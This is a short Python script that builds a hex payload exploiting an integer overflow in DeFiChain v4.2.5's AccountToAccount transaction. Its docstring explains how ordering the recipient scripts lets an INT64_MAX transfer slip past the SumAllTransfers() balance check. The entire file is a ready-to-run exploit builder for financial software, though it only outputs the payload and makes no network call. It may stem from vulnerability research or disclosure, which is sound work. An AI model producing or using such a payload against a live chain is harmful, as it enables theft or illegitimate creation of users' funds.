#!/usr/bin/env python3
"""Build DeFiChain v4.2.5 AccountToAccount DfTx overflow payload (no keys, no network).
CBalances serialization: count uint8 + repeated (tokenId uint32 LE, int64 LE amount).
CAccounts: count uint8 + repeated (CScript length-prefixed script, CBalances).
The 1-sat recipient script must sort lexicographically BEFORE the INT64_MAX recipient script
so the overflowing second Add is dropped by SumAllTransfers() in v4.2.5.
"""
import sys

def cscript(hex_script: str) -> bytes:
    b = bytes.fromhex(hex_script.removeprefix("0x"))
    assert 0 < len(b) < 253
    return bytes([len(b)]) + b

def balances(token_id: int, amount_sat: int) -> bytes:
    if amount_sat < 0:
        raise ValueError("negative amount")
    return bytes([1]) + token_id.to_bytes(4, "little") + amount_sat.to_bytes(8, "little", signed=True)

def build(from_script: str, small_script: str, large_script: str,
          token_id: int = 0, small_sat: int = 1, large_sat: int = (1 << 63) - 1) -> str:
    if bytes.fromhex(small_script.removeprefix("0x")) >= bytes.fromhex(large_script.removeprefix("0x")):
        raise SystemExit("small_script must lexicographically precede large_script")
    payload = (
        b"DfTx" + bytes([0x42])
        + cscript(from_script)
        + bytes([2])
        + cscript(small_script) + balances(token_id, small_sat)
        + cscript(large_script) + balances(token_id, large_sat)
    )
    return payload.hex()

if __name__ == "__main__":
    if len(sys.argv) < 4:
        raise SystemExit("usage: build_payload.py <from_script_hex> <small_script_hex> <large_script_hex> [token_id]")
    token_id = int(sys.argv[4]) if len(sys.argv) > 4 else 0
    print(build(sys.argv[1], sys.argv[2], sys.argv[3], token_id))
